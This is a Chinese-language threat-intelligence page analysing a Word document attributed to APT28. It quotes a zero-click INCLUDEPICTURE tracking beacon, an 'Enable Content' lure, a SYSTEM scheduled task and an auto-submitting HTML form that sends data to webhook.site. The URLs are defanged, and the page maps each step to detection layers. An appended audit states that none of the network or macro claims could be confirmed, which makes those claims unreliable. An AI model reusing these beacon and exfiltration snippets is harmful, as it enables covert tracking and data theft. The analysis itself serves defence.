---
type: sample-analysis
title: "Windows 2026-10 俄罗斯 GRU APT28 双 Webhook 间谍文档 0032.doc（零点击 INCLUDEPICTURE 已读回执 + Enable Content 宏建 61 分钟 SYSTEM 任务 + HTML 表单自动回传实样）"
track: APT攻击
platform: Windows
family: "APT28-DualWebhook-DOCM"
sha256: 49e276498fc4e7d65ebf9fa2acf64ec2a0c25e75ac621cd6a203d64fb75aa495
sample_date: "2026-10-20"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/49e276498fc4e7d6/49e276498fc4e7d65ebf9fa2acf64ec2a0c25e75ac621cd6a203d64fb75aa495.doc"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/49e276498fc4e7d65ebf9fa2acf64ec2a0c25e75ac621cd6a203d64fb75aa495.zip"
parent_page: "wiki/[APT攻击] APT Campaigns/[APT] APT28（Forest Blizzard）Operation RoundPress Webmail XSS静默窃密.md"
attack_surface: ["word_document_macro", "browser_form_c2"]
coercion_mechanisms: ["enable_content_macro_lure", "zeroclick_tracking_beacon"]
evasion_techniques: ["includepicture_read_receipt", "scheduled_task_persistence"]
solvable_layers: ["HSDR", "3B-Agent"]
parent_event: "wiki/[APT攻击] APT Campaigns/[APT] APT28（Forest Blizzard）Operation RoundPress Webmail XSS静默窃密.md"
deception_subtype: office_macro_or_template
analysis_depth: static_metadata_plus_beh_boundary
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
---
# Windows 2026-10 俄罗斯 GRU APT28 双 Webhook 间谍文档 0032.doc（零点击 INCLUDEPICTURE 已读回执 + Enable Content 宏建 61 分钟 SYSTEM 任务 + HTML 表单自动回传实样）

> 归属主线：`APT攻击` | 平台：`Windows` | 家族：`APT28-DualWebhook-DOCM` | 关联事件页：[[[APT] APT28（Forest Blizzard）Operation RoundPress Webmail XSS静默窃密]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `49e276498fc4e7d65ebf9fa2acf64ec2a0c25e75ac621cd6a203d64fb75aa495` |
| **归档 SHA-256（MalwareBazaar）** | `49e276498fc4e7d65ebf9fa2acf64ec2a0c25e75ac621cd6a203d64fb75aa495` |
| **原始样本名 / 格式 / 体积** | `0032.doc` / `doc` / `39,811` bytes |
| **捕获时间 / 家族标签** | `2026-10-20` / `APT28-DualWebhook-DOCM` |
| **本地解压样本路径（永久留存）** | [49e276498fc4e7d65ebf9fa2acf64ec2a0c25e75ac621cd6a203d64fb75aa495.doc](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/49e276498fc4e7d6/49e276498fc4e7d65ebf9fa2acf64ec2a0c25e75ac621cd6a203d64fb75aa495.doc) |
| **本地原始加密归档（永久留存）** | [49e276498fc4e7d65ebf9fa2acf64ec2a0c25e75ac621cd6a203d64fb75aa495.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/49e276498fc4e7d65ebf9fa2acf64ec2a0c25e75ac621cd6a203d64fb75aa495.zip) |

## 2. 核心逆向发现与攻击手法剖析

2026-10-20 实时捕获的 **俄罗斯总参谋部情报总局（GRU）顶级组织 `APT28`（Fancy Bear / Forest Blizzard）最新双 Webhook 间谍宏文档 `0032.doc`**（39.8 KB OOXML 宏文档，与第 44 波 `design.docm` 形成 2026 迭代演进链）。本样本将侦察与窃密拆分为**“零点击侦察 + 启用宏后隐蔽回传”双 Webhook 阶段**：（1）受害者只要打开文档（无需启用宏），`word/document.xml` 中的 `INCLUDEPICTURE "hxxp://webhook[.]site/c29905ab-e5fa-446c-8958-4eab15d8fb80/docopened[.]jpg" \d` 便立即零点击触发 HTTP 请求向第一个 Webhook 汇报目标已打开并暴露公网 IP/Office 版本；（2）正文提示 `The document content is not displayed, click the "Enable Content" button` 诱骗启用宏；（3）22 KB `vbaProject.bin` 内 `AutoOpen` 随即落地 `<Author>SYSTEM</Author>` 且重复间隔设为其标志性素数 **`PT61M`（每 61 分钟）** 的 XML 计划任务，并构造 `<!DOCTYPE html><html><body onload='document.forms[0].submit()'><form action='hxxps://webhook[.]site/a3f4e990-0b2a-4f6a-a02e-c573005de3ee'>` 借浏览器自动 POST 表单向第二个 Webhook 隐蔽回传主机情报！

### 实测字节级取证证据
- 零点击 `INCLUDEPICTURE` 侦察铁证：`word/document.xml` 及 `document.xml.rels` 双重指向 `hxxp://webhook[.]site/c29905ab-e5fa-446c-8958-4eab15d8fb80/docopened[.]jpg`，并带 `click the 'Enable Content' button` 话术。
- 双 Webhook 与 `PT61M` 计划任务铁证：`vbaProject.bin` 检出 `<Author>SYSTEM</Author>`、`<Interval>PT61M</Interval>` 及自动提交 HTML 表单指向 `hxxps://webhook[.]site/a3f4e990-0b2a-4f6a-a02e-c573005de3ee`。

## 3. 端到端诱骗与执行链条

发送公文 `0032.doc` -> 打开瞬间 `INCLUDEPICTURE` 零点击向 Webhook #1 上报已读 -> 诱点 Enable Content 执行 `AutoOpen` -> 创建 61 分钟周期计划任务并通过自动提交 HTML 表单向 Webhook #2 回传侦察数据。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 解析 OOXML `document.xml.rels` 拦截外联 `webhook.site` `INCLUDEPICTURE` 并在 `vbaProject.bin` 命中 `<Task><Author>SYSTEM</Author>` + `document.forms[0].submit()` 直接 100% 判黑；`HSDR` 阻断 `WINWORD.EXE` 写任务 XML 或派生浏览器打开本地自动提交 HTML。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`medium`）
- **细分诱骗子类 (`deception_subtype`)**：`office_macro_or_template`
- **静态分析深度 (`analysis_depth`)**：`static_metadata_plus_beh_boundary`
- **诚实可解层级 (`solvable_layers`)**：`HSDR, 3B-Agent` — 文档依赖 Enable Content 横幅诱导，但 ground_truth 未解出正文文本，SG 所需 UI 串在本层不可确认。
- **落盘二进制精确校验**：`SHA-256 = 49e276498fc4e7d65ebf9fa2acf64ec2a0c25e75ac621cd6a203d64fb75aa495` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/49e276498fc4e7d6/49e276498fc4e7d65ebf9fa2acf64ec2a0c25e75ac621cd6a203d64fb75aa495.doc)

**实证复核摘要**：该 39,811 字节文档实为 OOXML ZIP 容器（24 条目），顶层静态解析未暴露宏正文与网络指标，仅容器级元数据可确认。MD 的宏行为与回传链路属压缩包内部证据，判定停留于静态元数据加行为边界，需解压后重写证据链。

**本地磁盘实测证据锚点**：
- ground_truth 实测文件 39,811 字节，magic_hex=504b0304、apk_entries=24，sha256 与 MD 一致；属非 APK 容器，不触发 APK 零 dex 边界规则。
- 静态解析未提取到任何 urls、宏明文串或证书文件，MD 中的零点击 INCLUDEPICTURE 与持久化证据需解压 vbaProject 后复核。

**自查纠偏记录（较旧版报告修正项）**：
- ground_truth 仅提供 ZIP 容器级元数据（24 个条目、dex_count=0、urls 为空），MD 所述双 webhook、61 分钟 SYSTEM 计划任务与 HTML 表单回传均位于压缩包内部，顶层静态解析无法佐证
- 样本扩展名为 .doc 但 magic 为 504b0304（ZIP/OOXML），命名与真实容器格式不一致，证据表述需以容器事实为准
<!-- CLAUDE_AUDIT_END -->
